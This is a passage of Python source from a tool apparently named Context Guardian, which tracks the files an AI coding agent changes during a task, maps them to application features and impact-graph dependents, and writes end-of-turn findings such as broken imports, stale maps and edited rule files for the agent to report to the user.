    packages = [edge["specifier"] for edge in edges if specifier in (name for name, _ in _python_member_names(edge))]
    if not packages or _import_target_exists(project, importer, specifier):
        return False
    # `from src.pay import core`: no such module any more, but the package may define the name itself.
    dots = len(packages[0]) - len(packages[0].lstrip("."))
    folders = _python_import_roots(importer)
    if dots:
        folders = [posixpath.normpath(posixpath.join(posixpath.dirname(importer), *[".."] * (dots - 1)))]
    name = specifier.rsplit(".", 1)[1]
    for folder in folders:
        package = project / folder / packages[0].lstrip(".").replace(".", "/") / "__init__.py"
        try:
            source = package.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        if re.search(rf"^(async def|def|class)\s+{name}\b|^{name}\s*[:=]", source, re.MULTILINE):
            return False
        if any(
            binding["local"] == name and edge["specifier"].strip(".")
            for edge in extract_imports(source, "python", "__init__.py") for binding in edge["bindings"]
        ):
            return False
    return True


def _import_is_broken(project: Path, importer: str, specifier: str, line: int) -> bool:
    try:
        text = (project / importer).read_text(encoding="utf-8", errors="replace")
    except OSError:
        return False
    if importer.endswith(".py"):
        return _python_import_is_broken(project, importer, text, specifier)
    lines = text.splitlines()
    if 0 < line <= len(lines):
        lines = [lines[line - 1]]
    quoted = rf"['\"]{re.escape(specifier)}['\"]"
    # The map reads imports line by line, comments included; a comment breaks nothing.
    # `*` opens a comment line only at its start: `export * from "./pay"` is code.
    code = (re.sub(r"^\s*\*.*$|(^|\s)(//|#).*$|/\*.*?(\*/|$)", " ", text) for text in lines)
    if not any(re.search(quoted, text) for text in code):
        return False
    return not _import_target_exists(project, importer, specifier)


def compact_report(
    project: Path,
    profile: dict[str, Any],
    files: list[str],
    *,
    map_data: dict[str, Any] | None = None,
    map_status: str | None = None,
    depth: int = 3,
    validation_level: str = "quick",
    carryover: dict[str, Any] | None = None,
    freshness: dict[str, Any] | None = None,
    baseline: dict[str, Any] | None = None,
) -> dict[str, Any]:
    features_by_id = {f["id"]: f for f in profile.get("features", [])}
    selected_by_id: dict[str, dict[str, Any]] = {}

    for feature in profile.get("features", []):
        matched = sorted(
            path
            for path in files
            if any(path_matches(path, pattern) for pattern in feature.get("triggers", []))
        )
        if not matched:
            continue
        selected_by_id[feature["id"]] = {
            "id": feature["id"],
            "matched_by": ["trigger"],
            "matched_count": len(matched),
            "matched_files": matched[:FEATURE_MATCH_LIMIT],
            "matched_files_truncated": len(matched) > FEATURE_MATCH_LIMIT,
            "impact_hop": 0,
            "impact_reasons": [],
        }

    impact_summary: dict[str, Any] | None = None
    impacted_file_paths: list[str] = []
    impacted_symbol_names: list[str] = []

    if map_data is not None:
        actual_map_status = "loaded"
        freshness = freshness or check_map_freshness(project, map_data)
        if not freshness["is_fresh"]:
            actual_map_status = "stale"
        graph = _with_carryover(map_data, carryover)
        seeds = matching_node_ids(graph, paths=files, symbols=[]) if files else set()
        # Everything is selected from the complete traversal. The limits below
        # apply only to the lists that are printed.
        traversal = traverse_impact(
            graph, seeds, depth=depth, direction="dependents", edge_kinds=None
        )
        hops, node_by_id = traversal["hops"], traversal["nodes"]
        reached = sorted(set(hops) - seeds, key=lambda node_id: (hops[node_id], node_id))
        impact_summary = {
            "seed_count": len(seeds),
            "visited_node_count": len(hops),
            "impacted_node_count": len(reached),
            "depth_reached": max(hops.values(), default=0),
        }
        for node_id in reached:
            node = node_by_id[node_id]
            if node.get("kind") == "feature":
                feature_id = node_id.split(":", 1)[1] if ":" in node_id else node_id
                entry = selected_by_id.get(feature_id)
                if entry is not None:
                    entry["matched_by"].append("impact")
                    entry["impact_hop"] = hops[node_id]
                else:
                    selected_by_id[feature_id] = {
                        "id": feature_id,
                        "matched_by": ["impact"],
                        "matched_count": 0,
                        "matched_files": [],
                        "matched_files_truncated": False,
                        "impact_hop": hops[node_id],
                        "impact_reasons": [],
                        "used_by": _impact_examples(traversal, node_id, seeds),
                    }
            elif node.get("kind") == "file" and node.get("path"):
                impacted_file_paths.append(node["path"])
            elif node.get("kind") == "symbol" and node.get("name"):
                impacted_symbol_names.append(node["name"])
        impacted_file_paths = list(dict.fromkeys(impacted_file_paths))
        impacted_symbol_names = list(dict.fromkeys(impacted_symbol_names))
    else:
        actual_map_status = map_status or "not-found"

    # Transitive feature dependency selection
    dep_queue = list(selected_by_id.keys())
    visited_deps = set(dep_queue)
    while dep_queue:
        current_fid = dep_queue.pop(0)
        current_def = features_by_id.get(current_fid)
        if not current_def:
            continue
        for dep_id in current_def.get("depends_on", []):
            dep_def = features_by_id.get(dep_id)
            if not dep_def:
                continue
            if dep_id in selected_by_id:
                entry = selected_by_id[dep_id]
                if "dependency" not in entry["matched_by"]:
                    entry["matched_by"].append("dependency")
            else:
                selected_by_id[dep_id] = {
                    "id": dep_id,
                    "matched_by": ["dependency"],
                    "matched_count": 0,
                    "matched_files": [],
                    "matched_files_truncated": False,
                    "impact_hop": selected_by_id[current_fid].get("impact_hop", 0) + 1,
                    "impact_reasons": [f"depends on feature {current_fid}"],
                }
            if dep_id not in visited_deps:
                visited_deps.add(dep_id)
                dep_queue.append(dep_id)

    ranked = sorted(
        selected_by_id.values(),
        key=lambda item: (
            0 if "trigger" in item["matched_by"] else 1,
            item.get("impact_hop", 0),
            0 if "impact" in item["matched_by"] else 1,
            item["id"],
        ),
    )
    # A wide change reaches most features of an application. Reading every note
    # selects nothing, so only the changed features and the nearest others are
    # selected; the rest are named, never dropped silently.
    direct_count = sum("trigger" in item["matched_by"] for item in ranked)
    selected_features = ranked[:direct_count + NEAREST_FEATURE_LIMIT]
    others = ranked[len(selected_features):]
    also_affected = [item["id"] for item in others if "impact" in item["matched_by"]]
    also_depends_on = [item["id"] for item in others if "impact" not in item["matched_by"]]
    references: set[str] = set(profile.get("global_invariants", []))
    validation: set[str] = set()
    for item in selected_features:
        definition = features_by_id.get(item["id"], {})
        references.update(definition.get("references", []))
        references.update(definition.get("invariants", []))
        validation.update(definition.get("validation", []))

    commands = profile.get("commands", {}) if isinstance(profile.get("commands"), dict) else {}
    quick_cmds = commands.get("quick", [])
    full_cmds = commands.get("full", [])

    # Validation planning
    validation_plan: list[dict[str, str]] = []
    seen_plan_cmds: set[str] = set()

    if validation_level in ("quick", "all"):
        for cmd in quick_cmds:
            if cmd not in seen_plan_cmds:
                validation_plan.append(
                    {
                        "command": cmd,
                        "source": "global-quick",
                        "level": "quick",
                        "safety": command_safety(cmd, profile, project),
                    }
                )
                seen_plan_cmds.add(cmd)
    if validation_level in ("full", "all"):
        for cmd in full_cmds:
            if cmd not in seen_plan_cmds:
                validation_plan.append(
                    {
                        "command": cmd,
                        "source": "global-full",
                        "level": "full",
                        "safety": command_safety(cmd, profile, project),
                    }
                )
                seen_plan_cmds.add(cmd)

    for feat in selected_features:
        feat_id = feat["id"]
        feat_def = features_by_id.get(feat_id, {})
        for cmd in feat_def.get("validation", []):
            if cmd not in seen_plan_cmds:
                validation_plan.append(
                    {
                        "command": cmd,
                        "source": f"feature:{feat_id}",
                        "level": "feature",
                        "safety": command_safety(cmd, profile, project),
                    }
                )
                seen_plan_cmds.add(cmd)

    read, outside = split_by_location(project, references)
    report: dict[str, Any] = {
        "status": "ok",
        "project": str(project),
        "app_id": profile["app_id"],
        "map_status": actual_map_status,
        "changed_count": len(files),
        "changed_files": files[:REPORT_PATH_LIMIT],
        "changed_files_truncated": len(files) > REPORT_PATH_LIMIT,
        "selected_features": selected_features,
        "also_affected_features": also_affected,
        "read": read,
        **({"read_outside_project": outside} if outside else {}),
        "feature_validation": sorted(validation),
        "quick_commands": quick_cmds,
        "validation_level": validation_level,
        "validation_plan": validation_plan,
        # Only source code is expected to belong to a feature; a README, a settings
        # file or what Context Guardian wrote itself is not a gap.
        "coverage_gap": bool(source_files(files) and not selected_features),
    }

    if also_depends_on:
        report["also_depends_on_features"] = also_depends_on

    if map_data is not None:
        report["map_freshness"] = freshness
        report["impact_summary"] = impact_summary
        # Nearest first, so what a limit cuts off is what matters least.
        report["impacted_file_count"] = len(impacted_file_paths)
        report["impacted_files"] = impacted_file_paths[:IMPACT_REPORT_LIMIT]
        report["impacted_files_truncated"] = len(impacted_file_paths) > IMPACT_REPORT_LIMIT
        report["impacted_symbol_count"] = len(impacted_symbol_names)
        report["impacted_symbols"] = impacted_symbol_names[:IMPACT_REPORT_LIMIT]
        report["impacted_symbols_truncated"] = len(impacted_symbol_names) > IMPACT_REPORT_LIMIT

    twin_analysis = analyze_twin_synchronization(project, files, profile, baseline=baseline)
    report["twin_analysis"] = twin_analysis
    if twin_analysis["unsynchronized_count"] > 0:
        report["unsynchronized_twins"] = twin_analysis["unsynchronized_twins"]

    return report


def capture_baseline(project: Path) -> dict[str, Any]:
    project = project.expanduser().resolve()
    commit: str | None = None
    dirty_tracked: list[str] = []
    untracked: list[str] = []
    git_error: str | None = None
    try:
        commit = _head_commit(project)
        dirty_tracked = sorted(p for p in set(_git_dirty_paths(project, commit)) if _is_task_relevant_path(p))
        untracked = sorted(
            p
            for p in set(_git_lines(project, ["ls-files", "--others", "--exclude-standard", "-z"]))
            if _is_task_relevant_path(p)
        )
    except GitError as error:
        git_error = str(error)

    return {
        "commit": commit,
        "dirty_tracked": dirty_tracked,
        "dirty_hashes": {path: _untracked_identity(project, path) for path in dirty_tracked},
        "untracked": untracked,
        "untracked_hashes": _untracked_identities(project, untracked),
        "context_files": _curated_context_snapshot(project),
        "captured_at": datetime.now(timezone.utc).isoformat(),
        **({"git_error": git_error} if git_error else {}),
    }


def compute_task_delta(project: Path, baseline: dict[str, Any]) -> list[str]:
    """Files changed since the baseline. Raises GitError when git cannot tell."""
    project = project.expanduser().resolve()
    if baseline.get("git_error"):
        raise GitError(baseline["git_error"])
    head = _head_commit(project)
    dirty = set(_git_dirty_paths(project, head))
    untracked = set(_git_lines(project, ["ls-files", "--others", "--exclude-standard", "-z"]))
    delta = (dirty - set(baseline.get("dirty_tracked", []))) | (untracked - set(baseline.get("untracked", [])))

    # A task may commit its work before the completion hook runs. Dirty-worktree
    # inspection alone would then incorrectly report an empty task delta.
    before = baseline.get("commit")
    if head and before and head != before:
        delta.update(_git_changed_paths(project, f"{before}..{head}"))
    elif head and not before:
        # A repository whose first commit was created during the task.
        delta.update(_git_lines(project, ["ls-tree", "-r", "--name-only", "-z", head]))
    delta = {path for path in delta if _is_task_relevant_path(path)}

    # Files that already differed at the start are compared by content: git cannot
    # tell what this task did to them, nor whether one that was only staged or
    # committed meanwhile changed at all. Older run records lack `untracked_hashes`.
    recorded = {**(baseline.get("dirty_hashes") or {}), **(baseline.get("untracked_hashes") or {})}
    for path, identity in recorded.items():
        if _untracked_identity(project, path, identity) == identity:
            delta.discard(path)
        else:
            delta.add(path)

    return sorted(delta)


def begin_run(
    project: Path,
    *,
    runtime: str | None = None,
    session_id: str | None = None,
    turn_id: str | None = None,
) -> dict[str, Any]:
    project = project.expanduser().resolve()
    if not project.is_dir():
        raise LifecycleError(f"project directory not found: {project}")
    # The baseline skips what it cannot read, so a bad value would only show at `finish`.
    protected_name_parts()
    run_id = f"run-{os.urandom(8).hex()}"
    baseline = capture_baseline(project)
    now = datetime.now(timezone.utc).isoformat()
    record = {
        "schema_version": 1,
        "run_id": run_id,
        "status": "ACTIVE",
        "runtime": runtime or "generic",
        "session_id": session_id,
        "turn_id": turn_id,
        "retry_count": 0,
        "created_at": now,
        "updated_at": now,
        "baseline": baseline,
    }
    runs_dir = project_write_path(project, RUNS_RELATIVE_PATH)
    runs_dir.mkdir(parents=True, exist_ok=True)
    run_file = project_write_path(project, runs_dir / f"{run_id}.json")
    run_file.write_text(json.dumps(record, indent=2), encoding="utf-8")
    try:
        prune_run_records(project, keep_path=run_file)
    except OSError:
        pass
    return {
        "status": "ok",
        "run_id": run_id,
        "run_status": "ACTIVE",
        "created_at": now,
        "baseline_summary": {
            "commit": baseline.get("commit"),
            "dirty_tracked_count": len(baseline.get("dirty_tracked", [])),
            "untracked_count": len(baseline.get("untracked", [])),
        },
        **({"warning": f"Changes made in this task cannot be checked: {baseline['git_error']}"}
           if "git_error" in baseline else {}),
    }


def _seconds_since(timestamp: Any) -> float:
    try:
        return time.time() - datetime.fromisoformat(timestamp).timestamp()
    except (TypeError, ValueError):
        return float("inf")


def resume_run(
    project: Path, run_id: Any, *, session_id: str | None = None, turn_id: str | None = None
) -> dict[str, Any] | None:
    """Go on with the run an interrupted turn of this session left open.

    A new baseline would take what that turn changed for granted, and nobody
    would ever check it. None when there is no such run, or only an old one.
    """
    try:
        record = load_run(project, run_id)
    except LifecycleError:
        return None
    if (
        record.get("status") not in ("ACTIVE", "CLEAN") or record.get("session_id") != session_id
        or not isinstance(record.get("baseline"), dict) or record["baseline"].get("git_error")
        or _seconds_since(record.get("updated_at")) > OPEN_RUN_SECONDS
    ):
        return None
    record.update(status="ACTIVE", turn_id=turn_id, retry_count=0)
    save_run(project, record)
    return {"status": "ok", "run_id": run_id, "run_status": "ACTIVE", "resumed": True,
            "created_at": record.get("created_at")}


def other_sessions_at_work(project: Path, record: dict[str, Any]) -> bool:
    """Whether another session had a run in this folder while this one was open.

    Git shows what changed in a folder, not who changed it.
    """
    age = _seconds_since(record.get("created_at"))
    for path in (project / RUNS_RELATIVE_PATH).glob("run-*.json"):
        try:
            idle = time.time() - path.stat().st_mtime
            if path.stem == record["run_id"] or idle > max(age, OPEN_RUN_SECONDS):
                continue
            other = json.loads(path.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            continue
        if not isinstance(other, dict) or (
            other.get("session_id") and other.get("session_id") == record.get("session_id")
        ):
            continue
        # Written during this run, or started by a hook before it and not finished since.
        if idle <= age or (other.get("status") == "ACTIVE" and other.get("session_id")):
            return True
    return False


def onboarded_folder(project: Path, run_id: str | None = None) -> Path:
    """The application a lifecycle command is about, when started in a folder inside it.

    With `run_id`, the folder that holds the record of that run.
    """
    for folder in (project, *project.parents):
        if run_id is None:
            found = (folder / PROFILE_RELATIVE_PATH).is_file()
        else:
            found = bool(RUN_ID_PATTERN.match(run_id)) and (folder / RUNS_RELATIVE_PATH / f"{run_id}.json").is_file()
        if found:
            return folder
    if run_id is not None:
        return project  # `load_run` explains what is missing
    raise LifecycleError(
        f"no {PROFILE_RELATIVE_PATH.as_posix()} in {project} or a folder above it. Start in the application's "
        f"folder, or onboard it first: {CLI_COMMAND} bootstrap --project <application folder>"
    )


def prune_run_records(
    project: Path,
    *,
    now: float | None = None,
    retention_seconds: float = RUN_RETENTION_SECONDS,
    keep: int = RUN_RECORD_LIMIT,
    keep_path: Path | None = None,
) -> int:
    """Delete run and session records older than the retention window or past the cap."""
    try:
        runs_dir = project_write_path(project, RUNS_RELATIVE_PATH)
    except MapError:
        return 0  # a runs directory that leads out of the project is never pruned
    if not runs_dir.is_dir():
        return 0
    now = time.time() if now is None else now
    entries: list[tuple[float, Path]] = []
    for path in runs_dir.glob("*.json"):
        try:
            if path.is_file() and not path.is_symlink():
                entries.append((path.stat().st_mtime, path))
        except OSError:
            continue
    entries.sort(key=lambda item: item[0], reverse=True)
    removed = 0
    for index, (mtime, path) in enumerate(entries):
        if keep_path is not None and path == keep_path:
            continue
        if now - mtime > retention_seconds or index >= keep:
            try:
                path.unlink()
                removed += 1
            except OSError:
                pass
    return removed


def load_run(project: Path, run_id: str) -> dict[str, Any]:
    if not isinstance(run_id, str) or not RUN_ID_PATTERN.match(run_id):
        raise LifecycleError(f"invalid run_id: {run_id}")
    run_file = project / RUNS_RELATIVE_PATH / f"{run_id}.json"
    if not run_file.is_file():
        raise LifecycleError(f"run record not found: {run_id}")
    try:
        return json.loads(run_file.read_text(encoding="utf-8"))
    except Exception as exc:
        raise LifecycleError(f"failed to read run record: {exc}") from exc


def save_run(project: Path, record: dict[str, Any]) -> None:
    run_id = record["run_id"]
    runs_dir = project_write_path(project, RUNS_RELATIVE_PATH)
    runs_dir.mkdir(parents=True, exist_ok=True)
    run_file = project_write_path(project, runs_dir / f"{run_id}.json")
    record["updated_at"] = datetime.now(timezone.utc).isoformat()
    run_file.write_text(json.dumps(record, indent=2), encoding="utf-8")


def get_run_status(project: Path, run_id: str) -> dict[str, Any]:
    record = load_run(project, run_id)
    delta = compute_task_delta(project, record["baseline"])
    return {
        "status": "ok",
        "run_id": run_id,
        "run_status": record.get("status", "ACTIVE"),
        "retry_count": record.get("retry_count", 0),
        "created_at": record.get("created_at"),
        "updated_at": record.get("updated_at"),
        "delta_files_count": len(delta),
        "delta_files": delta[:REPORT_PATH_LIMIT],
        "context_files": changed_context_files(project, record["baseline"]),
    }


def engine_command(subcommand: str, project: Path) -> str:
    """A copy-pasteable engine command that works from any directory."""
    return f"{CLI_COMMAND} {subcommand} --project {shlex.quote(str(project))}"


def _map_auto_refresh_enabled(project: Path) -> bool:
    try:
        profile = load_profile(project)
    except ProfileError:
        return True
    options = profile.get("map")
    if isinstance(options, dict) and options.get("auto_refresh") is False:
        return False
    return True


def refresh_map_if_stale(project: Path, map_path: Path = MAP_RELATIVE_PATH) -> dict[str, Any]:
    """Bring the generated map up to date. Generated data only; never curated files."""
    return _refresh_map(project, map_path)[0]


def _refresh_map(
    project: Path, map_path: Path
) -> tuple[dict[str, Any], dict[str, Any] | None, dict[str, Any] | None, dict[str, Any] | None]:
    """Refresh the map and return (outcome, map before, map after, freshness after).

    Knowing the freshness means hashing every file of the project, so it is
    handed on instead of being asked again by each later step.
    """
    project = project.expanduser().resolve()
    target = map_path if map_path.is_absolute() else project / map_path
    refresh = _map_auto_refresh_enabled(project)
    if not target.is_file():
        # The map is not in git, so a fresh clone starts without one.
        if not refresh or _loaded_profile(project) is None:
            return {"status": "absent"}, None, None, None
        try:
            built = build_application_map(project)
            write_application_map(project, built, map_path)
        except (MapError, OSError, ValueError) as exc:
            return {"status": "error", "error": str(exc)}, None, None, None
        return {"status": "created"}, None, built, {"status": "fresh", "is_fresh": True, "stale_reasons": []}
    existing: dict[str, Any] | None = None
    try:
        existing = load_application_map(project, map_path)
        if not refresh:
            return {"status": "disabled"}, existing, existing, None
        freshness = check_map_freshness(project, existing)
        if freshness["is_fresh"]:
            return {"status": "fresh"}, existing, existing, freshness
        started = time.monotonic()
        refreshed = refresh_application_map(project, existing, freshness=freshness)
        write_application_map(project, refreshed, map_path)
        return {
            "status": "refreshed",
            "reasons": freshness["stale_reasons"],
            "seconds": round(time.monotonic() - started, 3),
        }, existing, refreshed, {"status": "fresh", "is_fresh": True, "stale_reasons": []}
    except (MapError, OSError, ValueError) as exc:
        return ({"status": "error", "error": str(exc)} if refresh else {"status": "disabled"}), existing, existing, None


ISSUE_LIST_LIMIT = 5


def _more(count: int, limit: int = ISSUE_LIST_LIMIT) -> str:
    return f" and {count - limit} more" if count > limit else ""


def untouched_features(selected: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """Selected features that use the changed code while none of their own files changed."""
    return [
        item for item in selected if "impact" in item["matched_by"] and "trigger" not in item["matched_by"]
    ]


def turn_note(
    project: Path, features: list[dict[str, Any]], others: list[str], edited_notes: list[str]
) -> str:
    """What the agent should hear at the end of a turn that has no issue to report.

    `features` are entries of `untouched_features`, `others` the affected features
    beyond the nearest ones, `edited_notes` the feature notes this turn changed.
    """
    lines: list[str] = []
    if features:
        notes = {f["id"]: f.get("references", []) for f in (_loaded_profile(project) or {}).get("features", [])}
        lines.append("Context Guardian: features you did not edit use the code you changed.")
        for item in features:
            uses = "; ".join(f"{use['file']} uses {use['changed']}" for use in item.get("used_by", [])[:2])
            read = ", ".join(split_by_location(project, set(notes.get(item["id"], [])))[0][:2])
            lines.append(f"- {item['id']}" + (f": {uses}" if uses else "") + (f" (note: {read})" if read else ""))
        if others:
            lines.append(f"Further away: {', '.join(others[:10])}{_more(len(others), 10)}.")
        lines.append(
            "This is information, not an error. If you have not considered them yet, check that they "
            "still work with the change; tell the user only if something needs attention."
        )
    if edited_notes:
        lines.append(
            f"Context Guardian: feature notes edited in this turn: {', '.join(edited_notes[:ISSUE_LIST_LIMIT])}"
            f"{_more(len(edited_notes))}. If you have not told the user what changed there, do so in one sentence."
        )
    return "\n".join(lines)


def evaluate_issues(
    project: Path,
    delta_files: list[str],
    *,
    map_path: Path = MAP_RELATIVE_PATH,
    validation_level: str = "quick",
    map_data: dict[str, Any] | None = None,
    carryover: dict[str, Any] | None = None,
    context_changes: list[dict[str, str]] | None = None,
    freshness: dict[str, Any] | None = None,
    baseline: dict[str, Any] | None = None,
) -> tuple[list[dict[str, Any]], list[dict[str, Any]], dict[str, Any] | None]:
    """Judge a set of changed files. The single source of truth for findings.

    Both the end-of-turn hook (`finish_run`) and the background watcher call
    this, so a finding means the same thing however it was noticed. It reads;
    it writes nothing and keeps no run state, which is what makes it safe to
    call on a timer from outside any conversation.

    `map_data` and its `freshness` save work the caller has already done. `carryover` is what
    this change removed from the map (see `previous_map_slice`) and
    `context_changes` the profile, rules and notes it edited. `baseline` is the
    state the change began from; without one it is the last commit.
    """

    profile = None
    profile_error: str | None = None
    try:
        profile = load_profile(project)
    except ProfileError as error:
        # "Missing" and "malformed" send a person to two different places, so
        # they are not collapsed into one message. A profile that exists but does
        # not validate used to be reported as absent, which is a hunt for a file
        # that is sitting right there.
        profile_error = str(error) if (project / PROFILE_RELATIVE_PATH).is_file() else None

    target_map = (project / map_path).resolve() if not map_path.is_absolute() else map_path.resolve()
    if map_data is None and target_map.is_file():
        try:
            map_data = load_application_map(project, map_path)
        except MapError:
            pass

    if map_data is not None and freshness is None:
        try:
            freshness = check_map_freshness(project, map_data)
        except MapError as exc:  # git is silent; the map itself can still be used
            freshness = {"status": "unverified", "is_fresh": False, "stale_reasons": [str(exc)]}
    report = None
    if profile:
        report = compact_report(
            project,
            profile,
            delta_files,
            map_data=map_data,
            depth=3,
            validation_level=validation_level,
            carryover=carryover,
            freshness=freshness,
            baseline=baseline,
        )

    issues: list[dict[str, Any]] = []
    coverage_gaps: list[dict[str, Any]] = []

    if map_data is not None:
        # A map goes stale the moment any file is edited, so a stale map is the
        # normal state of every working tree. Raising it as a warning made every
        # edit end in a question to the user. It is recorded as lower routing
        # confidence instead; `finish` refreshes the map before evaluating, and
        # only a refresh that fails becomes an issue.
        if not freshness["is_fresh"]:
            coverage_gaps.append(
                {
                    "code": "stale-application-map",
                    "reasons": freshness["stale_reasons"],
                }
            )

    if profile_error:
        issues.append(
            {
                "code": "invalid-profile",
                "severity": "error",
                "message": f"Application profile is present but invalid: {profile_error}",
                "paths": [str(PROFILE_RELATIVE_PATH)],
                "action": "Correct .app-context/profile.json if this task broke it; otherwise tell the user.",
            }
        )
        coverage_gaps.append({"code": "invalid-profile", "reason": profile_error})
    elif not profile and delta_files:
        issues.append(
            {
                "code": "missing-profile",
                "severity": "warning",
                "message": "Repository does not have an application profile (.app-context/profile.json)",
                "paths": delta_files[:REPORT_PATH_LIMIT],
                "action": "Create an application profile or inspect files directly.",
            }
        )
        coverage_gaps.append({"code": "missing-profile", "paths": delta_files[:REPORT_PATH_LIMIT]})
    elif report and report.get("coverage_gap"):
        unmapped = source_files(delta_files)
        issues.append(
            {
                "code": "unmapped-change",
                "severity": "warning",
                "message": "Task changes are not covered by any feature triggers or map nodes",
                "paths": unmapped[:REPORT_PATH_LIMIT],
                "action": "Inspect affected files directly or update feature triggers.",
            }
        )
        coverage_gaps.append({"code": "unmapped-change", "paths": unmapped[:REPORT_PATH_LIMIT]})

    if report:
        for plan_item in report.get("validation_plan", []):
            if plan_item.get("safety", {}).get("tier") == "disallowed":
                reasons_str = "; ".join(plan_item["safety"].get("reasons", []))
                issues.append(
                    {
                        "code": "disallowed-validation-command",
                        "severity": "error",
                        "message": f"Disallowed command in validation plan: {plan_item['command']} ({reasons_str})",
                        "paths": [],
                        "action": "Take this command out of the profile if this task added it; otherwise tell the user.",
                    }
                )
                coverage_gaps.append(
                    {
                        "code": "disallowed-validation-command",
                        "command": plan_item["command"],
                        "reasons": plan_item["safety"].get("reasons", []),
                    }
                )

    # Keeping a feature note up to date is part of ordinary work, so an edited note
    # is only mentioned (see `turn_note`). A rule, the profile, or anything deleted
    # is what the whole check rests on: the person hears about it.
    weighty = [item for item in context_changes or [] if item["kind"] != "note" or item["change"] == "deleted"]
    if weighty:
        issues.append(
            {
                "code": "context-files-changed",
                "severity": "warning",
                "message": "Rules this project is checked against were edited: " + ", ".join(
                    f"{item['path']} ({item['change']})" for item in weighty[:ISSUE_LIST_LIMIT]
                ) + _more(len(weighty)),
                "paths": [item["path"] for item in weighty],
                "action": "Show the user what changed in these files and confirm it was intended.",
            }
        )

    not_checked: str | None = None
    unnoticed: dict[str, str | None] = {}
    if profile:
        try:
            unnoticed = _new_files_without_feature(project, delta_files, profile, map_data, baseline)
        except (GitError, MapError) as exc:
            not_checked = str(exc)
    unmapped_change = next((issue for issue in issues if issue["code"] == "unmapped-change"), None)
    if unnoticed and unmapped_change:  # one warning about the same files is enough
        unmapped_change["action"] += f" New files: {describe_files_without_feature(unnoticed)}."
    elif unnoticed:
        issues.append(
            {
                "code": "new-file-without-feature",
                "severity": "warning",
                "message": f"New source files that belong to no feature: {describe_files_without_feature(unnoticed)}",
                "paths": list(unnoticed)[:REPORT_PATH_LIMIT],
                "action": "Ask the user whether to add them to the triggers of the closest feature, or of a new one, "
                          "in .app-context/profile.json; until then no note is selected when they change.",
            }
        )

    broken = (carryover or {}).get("broken_imports", [])
    if broken:
        issues.append(
            {
                "code": "broken-import",
                "severity": "warning",
                "message": "Imports without a target after this change: " + ", ".join(
                    f"{item['file']} -> {item['import']}" for item in broken[:ISSUE_LIST_LIMIT]
                ) + _more(len(broken)),
                "paths": list(dict.fromkeys(item["file"] for item in broken))[:REPORT_PATH_LIMIT],
                "action": "Point these imports at the new location, or restore the file.",
            }
        )

    twin_analysis = report["twin_analysis"] if report else analyze_twin_synchronization(project, delta_files, profile)
    for unsync in twin_analysis.get("unsynchronized_twins", []):
        issues.append(
            {
                "code": "unsynchronized-platform-twin",
                "severity": "warning",
                "message": unsync["message"],
                "paths": unsync["touched"] + unsync["untouched"],
                "action": "Synchronize counterpart platform file or declare intentional divergence in profile.json.",
            }
        )
        coverage_gaps.append(
            {
                "code": "unsynchronized-platform-twin",
                "twin_id": unsync["id"],
                "touched": unsync["touched"],
                "untouched": unsync["untouched"],
            }
        )
    not_checked = (
        not_checked or twin_analysis.get("inventory_error") or twin_analysis.get("twin_project", {}).get("reason")
    )
    if delta_files and not_checked:
        coverage_gaps.append({"code": "new-files-and-twins-unknown", "reason": not_checked})

    return issues, coverage_gaps, report


SHARED_FOLDER_NOTE = (
    "Another session was working in this folder at the same time: a change you did not make is probably from it, "
    "so say that instead of asking about it."
)


def finish_run(
    project: Path,
    run_id: str,
    *,
    max_retries: int = DEFAULT_MAX_RETRIES,
    map_path: Path = MAP_RELATIVE_PATH,
    validation_level: str = "quick",
) -> dict[str, Any]:
    record = load_run(project, run_id)
    unverified: str | None = None
    try:
        delta_files = compute_task_delta(project, record["baseline"])
    except GitError as error:
        delta_files, unverified = [], str(error)
    context_changes = changed_context_files(project, record["baseline"])
    map_refresh: dict[str, Any] = {"status": "skipped"}
    before = after = freshness = None
    if delta_files:
        map_refresh, before, after, freshness = _refresh_map(project, map_path)

    # The refresh above forgets deleted files and who used them. An earlier
    # `finish` of the same run may already have refreshed the map, so what it
    # removed is kept in the run record.
    carryover = record.get("impact_carryover") or {"nodes": [], "edges": [], "broken_imports": []}
    carryover["broken_imports"] = [
        item for item in carryover["broken_imports"]
        if _import_is_broken(project, item["file"], item["import"], 0)
    ]
    if after is not None:
        if before is not None and after is not before:
            removed = previous_map_slice(before, after, delta_files)
            for key in ("nodes", "edges"):
                carryover[key] = carryover[key] + [x for x in removed[key] if x not in carryover[key]]
        found = newly_broken_imports(project, before, after, delta_files) if before is not None else []
        known = {(item["file"], item["import"]) for item in carryover["broken_imports"]}
        for item in found + imports_of_deleted_files(project, after, delta_files):
            if (item["file"], item["import"]) not in known:
                known.add((item["file"], item["import"]))
                carryover["broken_imports"].append(item)

    issues, coverage_gaps, report = evaluate_issues(
        project, delta_files, map_path=map_path, validation_level=validation_level,
        map_data=after, carryover=carryover, context_changes=context_changes, freshness=freshness,
        baseline=record["baseline"],
    )
    if unverified:
        coverage_gaps.append({"code": "changes-unknown", "reason": unverified})
    selected = report["selected_features"] if report else []
    untouched = [item["id"] for item in untouched_features(selected)]
    also_affected = report["also_affected_features"] if report else []
    if map_refresh.get("status") == "error":
        issues.append(
            {
                "code": "map-refresh-failed",
                "severity": "warning",
                "message": f"Application map could not be refreshed: {map_refresh.get('error')}",
                "paths": [],
                "action": f"Run `{engine_command('build-map', project)}` and check the error.",
            }
        )

    # A warning is something a person should hear about, not something an agent
    # should be forced to fix on its own. Only an error is worth sending the agent
    # back for, and errors are always about the profile, which belongs to the
    # person: the agent repairs it only when this task changed it. Everything else
    # is reported, and the agent is told to put it to the user first. Blocking on
    # warnings is what turned a stale map into a locked conversation.
    errors = [issue for issue in issues if issue.get("severity") == "error"]
    warnings = [issue for issue in issues if issue.get("severity") != "error"]
    current_retries = record.get("retry_count", 0)
    edited_profile = any(item["kind"] == "profile" for item in context_changes)

    if not issues and unverified:
        # "Nothing changed" and "cannot tell what changed" are different answers.
        decision = "error"
        record["status"] = "UNVERIFIED"
        summary = f"This task was not checked, because git could not tell what changed: {unverified}"
    elif not issues:
        decision = "allow"
        record["status"] = "CLEAN"
        summary = "Context Guardian found no actionable issue."
        if untouched:
            summary = (
                f"No issue found. Features you did not edit use the changed code: {', '.join(untouched)}"
                f"{_more(len(untouched) + len(also_affected), len(untouched))}."
            )
    elif errors and edited_profile and current_retries < max_retries:
        decision = "retry"
        record["retry_count"] = current_retries + 1
        record["status"] = "ACTIVE"
        summary = (
            f"{len(errors)} error-level issue(s) found. Retry recommended "
            f"(attempt {record['retry_count']}/{max_retries})."
        )
